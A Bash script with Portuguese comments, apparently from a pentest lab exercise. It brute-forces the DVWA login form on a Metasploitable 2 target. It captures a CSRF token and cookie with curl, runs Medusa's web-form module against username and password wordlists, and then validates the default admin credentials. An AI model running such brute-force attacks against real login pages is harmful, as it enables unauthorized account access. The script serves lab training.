#!/bin/bash
# =====================================================================
# Script: 02-dvwa-web-bruteforce.sh
# Objetivo: Automatizar tentativas de login no formulário web do DVWA
#           (nível de segurança "low"), hospedado no Metasploitable 2.
# =====================================================================

ALVO="192.168.56.102"
URL_LOGIN="http://$ALVO/dvwa/login.php"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[+] Etapa 1 - Captura do token CSRF e do cookie PHPSESSID"
curl -s -c cookies.txt "$URL_LOGIN" | grep -o "user_token' value='[^']*" | cut -d "'" -f3 > token.txt

echo "[+] Etapa 2 - Ataque de força bruta via módulo web-form do Medusa"
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"login.php" \
       -t 4

# Alternativa utilizando o módulo http do Medusa com autenticação em formulário,
# simulando o envio dos campos username / password / Login / user_token

echo "[+] Etapa 3 - Validação da credencial encontrada via curl"
curl -s -b cookies.txt -c cookies.txt \
     -d "username=admin&password=password&Login=Login&user_token=$(cat token.txt)" \
     "$URL_LOGIN" | grep -i "Welcome"
